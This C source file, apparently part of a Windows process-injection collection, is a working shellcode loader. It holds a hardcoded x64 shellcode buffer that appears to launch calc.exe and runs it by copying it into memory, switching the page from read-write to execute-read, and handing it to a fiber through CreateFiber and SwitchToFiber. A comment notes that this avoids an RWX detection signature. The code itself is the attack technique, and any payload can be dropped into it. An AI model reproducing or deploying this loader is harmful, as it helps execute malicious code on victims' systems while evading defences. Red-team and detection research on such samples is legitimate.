/*
*  original example from @Udayveer17 
*  https://github.com/Udayveer17/windows-injections/blob/main/fiber-injection/Fiber.c
*  payload buffer swapped by @toneillcodes for windows-process-injection repo
*  cl.exe fiber-basic-injection.c
*/
#include <windows.h>
#include <stdio.h>

// placeholder shellcode
unsigned char payload[] = 
    "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
    "\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
    "\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
    "\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
    "\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
    "\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
    "\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
    "\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
    "\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
    "\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
    "\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
    "\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
    "\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
    "\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
    "\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
    "\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
    "\x6f\x87\xff\xd5\xbb\xe0\x1d\x2a\x0a\x41\xba\xa6\x95\xbd"
    "\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
    "\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
    "\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";

int main() {
    LPVOID mainFiber = NULL;
    LPVOID lpBuf  = NULL;
    DWORD oldProtect;


    // convert current thread into a fiber you MUST do this before calling CreateFiber if you skip this, CreateFiber will fail
    mainFiber = ConvertThreadToFiber(NULL);
    if (!mainFiber) {
        printf("ConvertThreadToFiber failed: %d\n", GetLastError());
        return 1;
    }

    // avoids the RWX signature you have in your current code
    lpBuf = VirtualAlloc(NULL, sizeof(payload), MEM_COMMIT | MEM_RESERVE,PAGE_READWRITE);
    if (!lpBuf) {
        printf("VirtualAlloc failed: %d\n", GetLastError());
        return 1;
    }

    // write shellcode into RW memory
    memcpy(lpBuf, payload, sizeof(payload));

    // flip protection to RX  no longer writable
    VirtualProtect(lpBuf, sizeof(payload), PAGE_EXECUTE_READ, &oldProtect);

    // CreateFiber(stackSize, entryPoint, parameter)  entryPoint is LPFIBER_START_ROUTINE basically a function pointer windows will call: entryPoint(parameter) when you SwitchToFiber
    LPVOID shellFiber = CreateFiber(
        0,                               // stack size, 0 = default
        (LPFIBER_START_ROUTINE)lpBuf,    // your shellcode address
        NULL                             // parameter passed to it (lpParam)
    );

    if (!shellFiber) {
        printf("CreateFiber failed: %d\n", GetLastError());
        return 1;
    }

   // THIS is where execution jumps to your payload the CPU saves the current fiber state and jumps to lpBuf
    SwitchToFiber(shellFiber);

    // SwitchToFiber(mainFiber) to return control
    printf("returned from fiber\n");

    // cleanup
    DeleteFiber(shellFiber);
    return 0;
}